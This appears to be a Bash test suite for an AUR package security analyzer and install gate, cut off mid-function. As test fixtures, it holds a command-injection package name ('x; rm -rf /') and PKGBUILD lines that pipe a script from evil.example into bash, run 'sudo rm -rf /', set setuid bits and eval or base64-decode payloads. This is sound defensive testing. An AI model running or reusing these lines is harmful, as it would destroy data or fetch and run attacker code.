#!/usr/bin/env bash
# ==============================================================================
# AUR 静态分析器测试骨架
# ==============================================================================
# 用法: bash tests/test-aur-audit.sh [filter]...
#   无参数运行全部测试；给定参数时运行名称包含任一 filter 的测试。
# ==============================================================================

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "$(readlink -f "${BASH_SOURCE[0]}")")" && pwd)"
PROJECT_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
ANALYZER="$PROJECT_ROOT/scripts/security/lib/aur-analyze.py"
AUDIT="${AUR_AUDIT_BIN:-$PROJECT_ROOT/scripts/security/aur-audit.sh}"
FIXTURES="$PROJECT_ROOT/tests/fixtures/aur"
CANARY="/tmp/opencode/aur-audit-must-not-exist"
TRUSTED="github.com,gitlab.com,aur.archlinux.org,codeberg.org"
TMP_ROOT="$(mktemp -d /tmp/opencode/aur-audit-cli.XXXXXX)"
trap 'rm -rf -- "$TMP_ROOT"' EXIT

# 隔离缓存与报告目录，避免污染真实 ~/.cache 与 reports/
audit_env() {
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$TMP_ROOT/cache" \
    AUR_AUDIT_REPORT_DIR="$TMP_ROOT/reports" \
    bash "$AUDIT" "$@"
}

# --- pkg.sh 集成测试脚手架（全部使用临时目录内的假 shim）-----------------------

pkg_make_config() {
    local dir="$1"
    mkdir -p "$dir"
    cat > "$dir/audit-config.yaml" <<'EOF'
security:
  aur_audit:
    enabled: true
    block_score: 60
    max_dep_depth: 2
    cache_ttl_hours: 24
    request_timeout_seconds: 15
    trusted_domains: [github.com, gitlab.com, aur.archlinux.org, codeberg.org]
    allow: []
EOF
}

pkg_make_inventory() {
    local dir="$1" p
    {
        printf 'packages:\n  pacman:\n'
        while IFS= read -r p; do
            [[ -n "$p" ]] && printf '    - %s\n' "$p"
        done < "$dir/pacman.txt"
        printf '  aur:\n'
        while IFS= read -r p; do
            [[ -n "$p" ]] && printf '    - %s\n' "$p"
        done < "$dir/aur.txt"
    } > "$dir/inventory.yaml"
}

pkg_make_shims() {
    local dir="$1" bin="$1/bin"
    mkdir -p "$bin" "$dir/tmp"
    cat > "$bin/sudo" <<'EOF'
#!/usr/bin/env bash
printf 'sudo %s\n' "$*" >> "$PKG_TEST_DIR/calls.log"
exec "$@"
EOF
    cat > "$bin/pacman" <<'EOF'
#!/usr/bin/env bash
printf 'pacman %s\n' "$*" >> "$PKG_TEST_DIR/calls.log"
case "${1:-}" in
    -Qe) cat "$PKG_TEST_DIR/explicit-installed" 2>/dev/null || true ;;
    -Qm) cat "$PKG_TEST_DIR/aur-installed" 2>/dev/null || true ;;
    -Q)
        p="${2:-}"
        v=$(cat "$PKG_TEST_DIR/version-$p" 2>/dev/null || printf '1.0-1')
        printf '%s %s\n' "$p" "$v"
        ;;
esac
exit 0
EOF
    cat > "$bin/yay" <<'EOF'
#!/usr/bin/env bash
printf 'yay %s\n' "$*" >> "$PKG_TEST_DIR/calls.log"
case "${1:-}" in
    -Quq) cat "$PKG_TEST_DIR/quq" 2>/dev/null || true ;;
    -Syu)
        if [[ -f "$PKG_TEST_DIR/mutate" ]]; then
            while IFS= read -r p; do
                [[ -z "$p" ]] && continue
                printf '{"Name":"%s","Version":"9.9.9-1","NumVotes":5,"Popularity":0.5,"Maintainer":"x"}\n' "$p" \
                    > "$AUR_AUDIT_FIXTURE_DIR/$p.meta.json"
            done < "$PKG_TEST_DIR/mutate"
        fi
        ;;
esac
exit 0
EOF
    chmod +x "$bin/sudo" "$bin/pacman" "$bin/yay"
    : > "$dir/calls.log"
}

pkg_run() {
    local dir="$1"; shift
    PATH="$dir/bin:$PATH" \
    PKG_TEST_DIR="$dir" \
    PKG_INVENTORY="$dir/inventory.yaml" \
    PKG_LOG_FILE="$dir/ops-log.md" \
    AUR_AUDIT_FIXTURE_DIR="${PKG_FIXTURES:-$FIXTURES}" \
    AUR_AUDIT_CONFIG="${PKG_AUDIT_CONFIG:-$dir/audit-config.yaml}" \
    AUR_AUDIT_CACHE_DIR="$dir/cache" \
    AUR_AUDIT_REPORT_DIR="$dir/reports" \
    TMPDIR="$dir/tmp" \
        bash "${PKG_BIN:-$PROJECT_ROOT/scripts/pkg.sh}" "$@"
}

PASS_COUNT=0
FAIL_COUNT=0
ASSERT_FAILED=false

# --- 断言工具 -----------------------------------------------------------------

assert_eq() {
    local expected="${1:-}" actual="${2:-}" msg="${3:-assert_eq}"
    if [[ "$expected" == "$actual" ]]; then
        printf '    [OK] %s\n' "$msg"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] %s (expected=%q, actual=%q)\n' "$msg" "$expected" "$actual" >&2
        return 1
    fi
}

assert_contains() {
    local haystack="${1:-}" needle="${2:-}" msg="${3:-assert_contains}"
    if [[ "$haystack" == *"$needle"* ]]; then
        printf '    [OK] %s\n' "$msg"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] %s (missing=%q)\n' "$msg" "$needle" >&2
        return 1
    fi
}

run_test() {
    local name="$1" test_fn="$2"
    ASSERT_FAILED=false
    printf '\n>>> %s\n' "$name"
    "$test_fn" || true
    if [[ "$ASSERT_FAILED" == "true" ]]; then
        printf '[FAIL] %s\n' "$name" >&2
        FAIL_COUNT=$((FAIL_COUNT + 1))
    else
        printf '[PASS] %s\n' "$name"
        PASS_COUNT=$((PASS_COUNT + 1))
    fi
}

json_field() {
    printf '%s' "$1" | jq -r "$2" 2>/dev/null || true
}

# --- 测试用例 -----------------------------------------------------------------

test_check_fixture_safe_and_risky() {
    local out rc=0 json rc_json=0 report

    out=$(audit_env check demo-safe) || rc=$?
    assert_eq 0 "$rc" "check demo-safe exit code"
    assert_contains "$out" "ALLOW" "safe verdict ALLOW"

    json=$(audit_env check demo-risky --json) || rc_json=$?
    assert_eq 0 "$rc_json" "check demo-risky --json exit code"
    assert_eq "true" "$(json_field "$json" '.verdict == "BLOCK"')" "risky verdict BLOCK"
    assert_contains "$json" "P1" "risky JSON includes P1"

    report=$(find "$TMP_ROOT/reports" -type f -name '*_demo-safe.json' -print -quit 2>/dev/null || true)
    if [[ -n "$report" ]] && jq -e . "$report" >/dev/null 2>&1; then
        printf '    [OK] safe report generated and valid JSON\n'
    else
        ASSERT_FAILED=true
        printf '    [FAIL] safe report missing or invalid JSON\n' >&2
    fi

    report=$(find "$TMP_ROOT/reports" -type f -name '*_demo-risky.json' -print -quit 2>/dev/null || true)
    if [[ -n "$report" ]] && jq -e . "$report" >/dev/null 2>&1; then
        printf '    [OK] risky report generated and valid JSON\n'
    else
        ASSERT_FAILED=true
        printf '    [FAIL] risky report missing or invalid JSON\n' >&2
    fi
}

test_check_rejects_bad_pkgname() {
    rm -f "$CANARY"
    local out rc=0
    out=$(audit_env check 'x; rm -rf /' 2>&1) || rc=$?
    if (( rc != 0 )); then
        printf '    [OK] invalid package name rejected (rc=%s)\n' "$rc"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] invalid package name was not rejected\n' >&2
    fi
    assert_contains "$out" "invalid package name" "invalid package name error message"
    if [[ -e "$CANARY" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] injected command was executed: %s\n' "$CANARY" >&2
    else
        printf '    [OK] injected command was not executed\n'
    fi
}

test_scan_installed_list() {
    local bin="$TMP_ROOT/bin" rc=0 rc_json=0 out json
    mkdir -p "$bin"
    cat > "$bin/pacman" <<'EOF'
#!/usr/bin/env bash
case "${1:-}" in
    -Qm|-Q) printf 'demo-safe 1.2.3-1\n' ;;
    *) exit 1 ;;
esac
EOF
    chmod +x "$bin/pacman"

    out=$(PATH="${bin}:${PATH}" \
        AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        AUR_AUDIT_CACHE_DIR="$TMP_ROOT/cache-scan" \
        AUR_AUDIT_REPORT_DIR="$TMP_ROOT/reports-scan" \
        bash "$AUDIT" scan) || rc=$?
    assert_eq 0 "$rc" "scan exit code"
    assert_contains "$out" "demo-safe" "scan table includes demo-safe"

    json=$(PATH="${bin}:${PATH}" \
        AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        AUR_AUDIT_CACHE_DIR="$TMP_ROOT/cache-scan" \
        AUR_AUDIT_REPORT_DIR="$TMP_ROOT/reports-scan" \
        bash "$AUDIT" scan --json) || rc_json=$?
    assert_eq 0 "$rc_json" "scan --json exit code"
    assert_eq "true" "$(json_field "$json" 'length == 1 and .[0].package == "demo-safe"')" \
        "scan --json is an array with demo-safe"
}

test_unknown_source_blocks() {
    local out rc=0
    out=$(AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        AUR_AUDIT_CACHE_DIR="$TMP_ROOT/cache-nosrc" \
        AUR_AUDIT_REPORT_DIR="$TMP_ROOT/reports-nosrc" \
        bash "$AUDIT" check demo-nosrc --json) || rc=$?
    assert_eq 0 "$rc" "check demo-nosrc exit code"
    assert_contains "$out" "UNKNOWN_SOURCE" "UNKNOWN_SOURCE finding present"
    assert_eq "unavailable" "$(json_field "$out" '.source_status')" "source_status unavailable"
    # spec 第 90 行：JSON verdict 保持 REVIEW；闸门（Task 3）负责按 BLOCK 处理。
    assert_eq "REVIEW" "$(json_field "$out" '.verdict')" "verdict stays REVIEW per spec line 90"
}

test_verify_version_contract() {
    local out rc=0 out2 rc2=0 out3 rc3=0
    out=$(audit_env verify demo-safe 1.2.3-1) || rc=$?
    assert_eq 0 "$rc" "verify unchanged exit 0"
    assert_eq "1.2.3-1" "$out" "verify prints current version"

    out2=$(audit_env verify demo-safe 0.0.1) || rc2=$?
    assert_eq 1 "$rc2" "verify changed exit 1"
    assert_eq "1.2.3-1" "$out2" "verify still prints current version"

    out3=$(audit_env verify 'x; rm -rf /' 1 2>/dev/null) || rc3=$?
    if (( rc3 != 0 )); then
        printf '    [OK] verify rejects invalid name (rc=%s)\n' "$rc3"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] verify accepted invalid name\n' >&2
    fi
}

test_disabled_config_exit4() {
    local cfg="$TMP_ROOT/disabled.yaml" err="$TMP_ROOT/disabled.stderr" out rc=0
    local scan_err="$TMP_ROOT/disabled-scan.stderr" scan_out scan_rc=0
    cat > "$cfg" <<'EOF'
security:
  aur_audit:
    enabled: false
EOF

    out=$(AUR_AUDIT_CONFIG="$cfg" \
        AUR_AUDIT_CACHE_DIR="$TMP_ROOT/cache-disabled" \
        AUR_AUDIT_REPORT_DIR="$TMP_ROOT/reports-disabled" \
        AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" check demo-safe --json 2>"$err") || rc=$?
    assert_eq 4 "$rc" "disabled check exit code"
    assert_eq "" "$out" "disabled check emits no stdout"
    assert_contains "$(cat "$err")" "disabled" "disabled check warns on stderr"
    if [[ "$out" == *verdict* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] disabled check emitted a verdict in stdout\n' >&2
    else
        printf '    [OK] disabled check emitted no verdict field\n'
    fi

    scan_out=$(AUR_AUDIT_CONFIG="$cfg" \
        AUR_AUDIT_CACHE_DIR="$TMP_ROOT/cache-disabled" \
        AUR_AUDIT_REPORT_DIR="$TMP_ROOT/reports-disabled" \
        AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" scan --json 2>"$scan_err") || scan_rc=$?
    assert_eq 4 "$scan_rc" "disabled scan exit code"
    assert_eq "" "$scan_out" "disabled scan emits no stdout"
    assert_contains "$(cat "$scan_err")" "disabled" "disabled scan warns on stderr"
    if [[ "$scan_out" == *verdict* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] disabled scan emitted a verdict in stdout\n' >&2
    else
        printf '    [OK] disabled scan emitted no verdict field\n'
    fi
}

test_analyzer_safe_fixture() {
    local meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}'
    local out rc=0
    # 故意传入不存在的 .SRCINFO：可选参数必须被容忍
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$FIXTURES/safe/PKGBUILD" \
        --srcinfo "$FIXTURES/safe/.SRCINFO" \
        --meta "$meta" \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    assert_eq 0 "$rc" "analyzer exit code"
    assert_eq "demo-safe" "$(json_field "$out" '.package')" "package"
    assert_eq "ALLOW" "$(json_field "$out" '.verdict')" "verdict"
    assert_eq "true" "$(json_field "$out" '.score < 30')" "score < 30"
    assert_eq "available" "$(json_field "$out" '.metadata_status')" "metadata_status"
    assert_eq "available" "$(json_field "$out" '.source_status')" "source_status"
}

test_analyzer_risky_fixture() {
    local meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}'
    local out rc=0
    # 故意省略 --srcinfo：该参数是可选的
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$FIXTURES/risky/PKGBUILD" \
        --meta "$meta" \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    assert_eq 0 "$rc" "analyzer exit code"
    assert_eq "BLOCK" "$(json_field "$out" '.verdict')" "verdict"
    assert_eq "true" "$(json_field "$out" '.score >= 60')" "score >= 60"

    local ids
    ids=$(json_field "$out" '.findings[].id')
    local id
    for id in P1 P2 P3 P4 P6 P7; do
        assert_contains "$ids" "$id" "findings include $id"
    done
    assert_eq "0" "$(json_field "$out" '[.findings[] | select((.evidence // "") == "" or (.evidence | length) > 120)] | length')" "findings have evidence <= 120 chars"
}

test_analyzer_never_executes_pkgbuild() {
    rm -f "$CANARY"
    # 先断言 fixture 中存在该 shell 命令文本，再确认分析器没有真正执行它
    assert_contains "$(cat "$FIXTURES/risky/PKGBUILD")" \
        "touch /tmp/opencode/aur-audit-must-not-exist" "risky fixture contains canary command"

    local out rc=0
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$FIXTURES/risky/PKGBUILD" \
        --meta '{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}' \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    assert_eq 0 "$rc" "analyzer exit code"
    assert_eq "BLOCK" "$(json_field "$out" '.verdict')" "verdict"
    if [[ -e "$CANARY" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] canary was created: %s\n' "$CANARY" >&2
    else
        printf '    [OK] canary was not created\n'
    fi
}

test_analyzer_unknown_source() {
    local missing="/tmp/opencode/aur-audit-no-such-PKGBUILD"
    rm -f "$missing"
    local meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}'
    local out rc=0
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$missing" \
        --meta "$meta" \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    assert_eq 0 "$rc" "analyzer exit code"
    assert_eq "REVIEW" "$(json_field "$out" '.verdict')" "unauditable source is REVIEW"
    assert_eq "unavailable" "$(json_field "$out" '.source_status')" "source_status"
    assert_eq "available" "$(json_field "$out" '.metadata_status')" "metadata_status"
    assert_contains "$(json_field "$out" '.findings[].id')" "UNKNOWN_SOURCE" "UNKNOWN_SOURCE finding"

    local out_both rc_both=0
    out_both=$(python3 "$ANALYZER" --pkgbuild "$missing") || rc_both=$?
    assert_eq 0 "$rc_both" "analyzer exit code (no metadata)"
    assert_eq "BLOCK" "$(json_field "$out_both" '.verdict')" "both sources unavailable is BLOCK"
}

test_analyzer_metadata_evidence_raw() {
    local meta='{"NumVotes":1,"Popularity":0.01,"OutOfDate":123456789,"Maintainer":"alice","LastModified":1}'
    local out rc=0
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$FIXTURES/safe/PKGBUILD" \
        --meta "$meta" \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    assert_eq 0 "$rc" "analyzer exit code"

    local ids
    ids=$(json_field "$out" '.findings[].id')
    local id ev
    for id in M1 M3 M4; do
        assert_contains "$ids" "$id" "finding $id present"
        ev=$(json_field "$out" ".findings[] | select(.id == \"$id\") | .evidence")
        assert_contains "$meta" "$ev" "$id evidence is a raw substring of --meta"
    done
}

test_analyzer_skip_comment_still_p7() {
    local tmpdir
    tmpdir=$(mktemp -d /tmp/opencode/aur-audit-skip.XXXXXX)
    cat > "$tmpdir/PKGBUILD" <<'EOF'
pkgname=demo-skip
pkgver=1.0.0
pkgrel=1
source=('https://evil.example/x.tar.gz')
sha256sums=('SKIP') # skipped
EOF
    local out rc=0
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$tmpdir/PKGBUILD" \
        --meta '{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}' \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    rm -rf "$tmpdir"
    assert_eq 0 "$rc" "analyzer exit code"
    assert_contains "$(json_field "$out" '.findings[].id')" "P7" "SKIP with trailing comment still triggers P7"
}

test_analyzer_multiline_skip_still_p7() {
    local tmpdir
    tmpdir=$(mktemp -d /tmp/opencode/aur-audit-multiline-skip.XXXXXX)
    cat > "$tmpdir/PKGBUILD" <<'EOF'
pkgname=demo-multiline-skip
pkgver=1.0.0
pkgrel=1
source=('https://evil.example/x.tar.gz')
sha256sums=(
  'SKIP'
)
EOF
    cat > "$tmpdir/PKGBUILD.git" <<'EOF'
pkgname=demo-multiline-git
pkgver=1.0.0
pkgrel=1
source=('git+https://github.com/x/demo.git?rev=abc123')
sha256sums=(
  'SKIP'
)
EOF
    local meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}'
    local out out_vcs rc=0 rc_vcs=0
    out=$(python3 "$ANALYZER" \
        --pkgbuild "$tmpdir/PKGBUILD" \
        --meta "$meta" \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc=$?
    assert_eq 0 "$rc" "analyzer exit code"
    assert_contains "$(json_field "$out" '.findings[].id')" "P7" "multi-line SKIP still triggers P7 for non-VCS"

    out_vcs=$(python3 "$ANALYZER" \
        --pkgbuild "$tmpdir/PKGBUILD.git" \
        --meta "$meta" \
        --trusted-domains "$TRUSTED" \
        --block-score 60) || rc_vcs=$?
    rm -rf "$tmpdir"
    assert_eq 0 "$rc_vcs" "analyzer exit code (VCS)"
    assert_eq "false" "$(json_field "$out_vcs" 'any(.findings[]; .id == "P7")')" "multi-line SKIP exempt for VCS"
}

# P7 应识别 makepkg 支持的所有校验和数组，而不只是 sha256sums。
# cursor-bin 使用 sha512sums + sha512sums[0]=... 索引覆盖，曾触发误报。
test_analyzer_checksum_algorithms() {
    local tmp="$TMP_ROOT/analyzer-checksums" rc=0
    mkdir -p "$tmp"
    local meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}'
    local case_name body out expect_p7
    local -a cases=(sha512_plain sha512_indexed b2sums sha512_skip_nonvcs sha512_skip_vcs)

    for case_name in "${cases[@]}"; do
        rc=0
        case "${case_name}" in
            sha512_plain)
                printf -v body '%s\n' \
                    'pkgname=demo-sum' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://evil.example/x.tar.gz')" \
                    "sha512sums=('arealhash')"
                expect_p7=false ;;
            sha512_indexed)
                printf -v body '%s\n' \
                    'pkgname=demo-sum' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://evil.example/x.tar.gz')" \
                    "sha512sums=('SKIP'" \
                    "sha512sums[0]=c9f7a3b01a4112dfe2d6518245dd132c60182e895cbfa52827d3ab8210a06e900f1fadfa57e9c983fefa3b7cf76c9d61b3caa5ffd0bfe76707b2f8fd466f3a40" \
                    ')'
                expect_p7=false ;;
            b2sums)
                printf -v body '%s\n' \
                    'pkgname=demo-sum' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://evil.example/x.tar.gz')" \
                    "b2sums=('arealhash')"
                expect_p7=false ;;
            sha512_skip_nonvcs)
                printf -v body '%s\n' \
                    'pkgname=demo-sum' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://evil.example/x.tar.gz')" \
                    "sha512sums=('SKIP')"
                expect_p7=true ;;
            sha512_skip_vcs)
                printf -v body '%s\n' \
                    'pkgname=demo-sum' 'pkgver=1' 'pkgrel=1' \
                    "source=('git+https://github.com/x/demo.git?rev=abc123')" \
                    "sha512sums=('SKIP')"
                expect_p7=false ;;
        esac
        printf '%s\n' "$body" > "$tmp/PKGBUILD"
        out=$(python3 "$ANALYZER" \
            --pkgbuild "$tmp/PKGBUILD" \
            --meta "$meta" \
            --trusted-domains "$TRUSTED" \
            --block-score 60) || rc=$?
        assert_eq 0 "$rc" "${case_name}: analyzer exit code"
        assert_eq "$expect_p7" \
            "$(json_field "$out" 'any(.findings[]; .id == "P7")')" \
            "${case_name}: P7 presence"
    done
}

# 表驱动补齐此前无直接断言的规则：P9 / P5 / P8 / M2 / 分数封顶。
test_analyzer_rules_table_driven() {
    local tmp="$TMP_ROOT/analyzer-table" rc=0
    mkdir -p "$tmp"
    local meta_ok='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"alice"}'
    local case_name body meta out expected_id expected_score
    local -a cases=(p9_eval p9_base64 p5_vcs_no_rev p8_external_script \
        m2_missing m2_orphan score_cap)

    for case_name in "${cases[@]}"; do
        rc=0
        case "${case_name}" in
            p9_eval)
                printf -v body '%s\n' \
                    'pkgname=demo-p9' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://github.com/x/demo.tar.gz')" \
                    "sha256sums=('abc123')" \
                    'build() {' '  eval "$PAYLOAD"' '}'
                meta="${meta_ok}"; expected_id=P9; expected_score=30 ;;
            p9_base64)
                printf -v body '%s\n' \
                    'pkgname=demo-p9b64' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://github.com/x/demo.tar.gz')" \
                    "sha256sums=('abc123')" \
                    'build() {' '  base64 -d payload.b64 > payload.out' '}'
                meta="${meta_ok}"; expected_id=P9; expected_score=30 ;;
            p5_vcs_no_rev)
                printf -v body '%s\n' \
                    'pkgname=demo-p5' 'pkgver=1' 'pkgrel=1' \
                    "source=('git+https://github.com/x/demo.git')" \
                    "sha256sums=('SKIP')" \
                    'build() {' '  echo ok' '}'
                meta="${meta_ok}"; expected_id=P5; expected_score=15 ;;
            p8_external_script)
                printf -v body '%s\n' \
                    'pkgname=demo-p8' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://github.com/x/demo.tar.gz')" \
                    "sha256sums=('abc123')" \
                    'build() {' '  bash build.sh' '}'
                meta="${meta_ok}"; expected_id=P8; expected_score=20 ;;
            m2_missing)
                printf -v body '%s\n' \
                    'pkgname=demo-m2' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://github.com/x/demo.tar.gz')" \
                    "sha256sums=('abc123')" \
                    'build() {' '  echo ok' '}'
                meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null}'
                expected_id=M2; expected_score=20 ;;
            m2_orphan)
                printf -v body '%s\n' \
                    'pkgname=demo-m2o' 'pkgver=1' 'pkgrel=1' \
                    "source=('https://github.com/x/demo.tar.gz')" \
                    "sha256sums=('abc123')" \
                    'build() {' '  echo ok' '}'
                meta='{"NumVotes":5,"Popularity":5.0,"OutOfDate":null,"Maintainer":"orphan"}'
                expected_id=M2; expected_score=20 ;;
            score_cap)
                printf -v body '%s\n' \
                    'pkgname=demo-cap' 'pkgver=1' 'pkgrel=1' \
                    "source=('git+https://evil.example/x.git' 'https://evil.example/x.sh')" \
                    'build() {' \
                    '  curl -fsSL https://evil.example/x.sh | bash' \
                    '  sudo rm -rf /' \
                    '  chmod 4755 foo' \
                    '  bash build.sh' \
                    '  eval "$PAYLOAD"' \
                    '}'
                meta='{"NumVotes":0,"Popularity":0.01,"OutOfDate":123456789,"LastModified":1}'
                expected_id=P9; expected_score=100 ;;
        esac

        printf '%s\n' "${body}" > "${tmp}/PKGBUILD"
        out=$(python3 "$ANALYZER" \
            --pkgbuild "${tmp}/PKGBUILD" \
            --meta "${meta}" \
            --trusted-domains "$TRUSTED" \
            --block-score 60) || rc=$?
        assert_eq 0 "$rc" "${case_name}: analyzer exit code"
        assert_contains "$(json_field "$out" '.findings[].id')" \
            "${expected_id}" "${case_name}: finding ${expected_id} present"
        assert_eq "${expected_score}" "$(json_field "$out" '.score')" \
            "${case_name}: score == ${expected_score}"
        if [[ "${case_name}" == p9_* ]]; then
            assert_eq "critical" \
                "$(json_field "$out" '.findings[] | select(.id == "P9") | .severity')" \
                "${case_name}: P9 severity is critical"
        fi
    done
}

test_gate_tsv_and_default_deny() {
    local tmp="$TMP_ROOT/gate-basic" out="$TMP_ROOT/gate-basic.tsv"
    local stdout="$tmp.stdout" stderr="$tmp.stderr" rc=0
    mkdir -p "$tmp"
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" \
        bash "$AUDIT" gate --out "$out" demo-safe demo-risky \
        </dev/null >"$stdout" 2>"$stderr" || rc=$?
    assert_eq 0 "$rc" "gate exit code (all packages processed)"
    if [[ -f "$out" ]]; then
        printf '    [OK] gate TSV file created\n'
    else
        ASSERT_FAILED=true
        printf '    [FAIL] gate TSV file missing\n' >&2
    fi

    local -a rows=()
    if [[ -f "$out" ]]; then
        mapfile -t rows < "$out"
    fi
    assert_eq 2 "${#rows[@]}" "gate TSV row count"

    local pkg verdict score reason
    if (( ${#rows[@]} > 0 )); then
        IFS=$'\t' read -r pkg verdict score reason <<<"${rows[0]}"
        assert_eq "demo-safe" "$pkg" "row 1 package"
        assert_eq "ALLOW" "$verdict" "row 1 verdict"
        assert_eq "" "$reason" "row 1 reason empty (approved)"
        assert_eq "true" "$(printf '%s' "$score" | jq -r 'type == "number"' 2>/dev/null || true)" \
            "row 1 score is numeric"
    fi
    if (( ${#rows[@]} > 1 )); then
        IFS=$'\t' read -r pkg verdict score reason <<<"${rows[1]}"
        assert_eq "demo-risky" "$pkg" "row 2 package"
        assert_eq "BLOCK" "$verdict" "row 2 verdict"
        if [[ -n "$reason" ]]; then
            printf '    [OK] row 2 has non-empty skip reason (%s)\n' "$reason"
        else
            ASSERT_FAILED=true
            printf '    [FAIL] row 2 reason is empty\n' >&2
        fi
    fi
    assert_contains "$(cat "$stdout")" "WARN" "WARN summary on stdout"
}

test_gate_recursive_deps() {
    local tmp="$TMP_ROOT/gate-deps" out="$TMP_ROOT/gate-deps.tsv"
    local stdout="$tmp.stdout" stderr="$tmp.stderr" rc=0
    mkdir -p "$tmp"
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" \
        bash "$AUDIT" gate --out "$out" demo-parent \
        </dev/null >"$stdout" 2>"$stderr" || rc=$?
    assert_eq 0 "$rc" "gate with AUR dep exit code"

    local -a rows=()
    [[ -f "$out" ]] && mapfile -t rows < "$out"
    assert_eq 1 "${#rows[@]}" "only the top-level package is in TSV"
    local pkg verdict score reason
    if (( ${#rows[@]} > 0 )); then
        IFS=$'\t' read -r pkg verdict score reason <<<"${rows[0]}"
        assert_eq "demo-parent" "$pkg" "top-level row package"
        assert_eq "BLOCK" "$verdict" "top-level skipped when dep blocked"
        assert_contains "$reason" "dep:demo-risky" "reason names the blocked dep"
    fi
    if grep -q '^demo-risky[[:space:]]' "$out" 2>/dev/null; then
        ASSERT_FAILED=true
        printf '    [FAIL] blocked dep appears as its own TSV row\n' >&2
    else
        printf '    [OK] blocked dep is not emitted as an approved row\n'
    fi

    local report
    report=$(find "$tmp/reports" -type f -name '*_demo-parent.json' -print -quit 2>/dev/null || true)
    if [[ -n "$report" ]] && jq -e . "$report" >/dev/null 2>&1; then
        assert_eq "true" "$(json_field "$(cat "$report")" 'any(.findings[]?; .id == "D1")')" \
            "D1 dep finding recorded in top-level JSON report"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] top-level JSON report missing\n' >&2
    fi
}

test_gate_rejects_bad_pkgname() {
    local tmp="$TMP_ROOT/gate-badname"
    local out="$tmp/out.tsv" rc=0
    mkdir -p "$tmp"
    rm -f "$CANARY"
    local err="$tmp/stderr"
    AUR_AUDIT_CACHE_DIR="$tmp/cache" AUR_AUDIT_REPORT_DIR="$tmp/reports" \
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" gate --out "$out" 'x; rm -rf /' \
        </dev/null >"$tmp/stdout" 2>"$err" || rc=$?
    assert_eq 2 "$rc" "gate invalid pkgname exit code 2 (usage error)"
    assert_contains "$(cat "$err")" "invalid package name" "gate invalid pkgname message"
    if [[ -e "$out" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] gate wrote TSV for invalid pkgname\n' >&2
    else
        printf '    [OK] gate wrote no TSV for invalid pkgname\n'
    fi
    if [[ -e "$CANARY" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] injected command was executed: %s\n' "$CANARY" >&2
    else
        printf '    [OK] injected command was not executed\n'
    fi
}

test_gate_yes_does_not_bypass() {
    local tmp="$TMP_ROOT/gate-yes"
    local out="$tmp/out.tsv" rc=0
    mkdir -p "$tmp"
    AUR_AUDIT_CACHE_DIR="$tmp/cache" AUR_AUDIT_REPORT_DIR="$tmp/reports" \
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" gate --yes --out "$out" demo-risky \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    assert_eq 0 "$rc" "--yes gate exit code"
    local pkg verdict score reason
    IFS=$'\t' read -r pkg verdict score reason < "$out"
    assert_eq "demo-risky" "$pkg" "--yes row package"
    assert_eq "BLOCK" "$verdict" "--yes does not change verdict"
    assert_eq "declined" "$reason" "--yes does not bypass no-tty default deny"
}

test_gate_whitelist_reports_without_prompt() {
    local tmp="$TMP_ROOT/gate-allow"
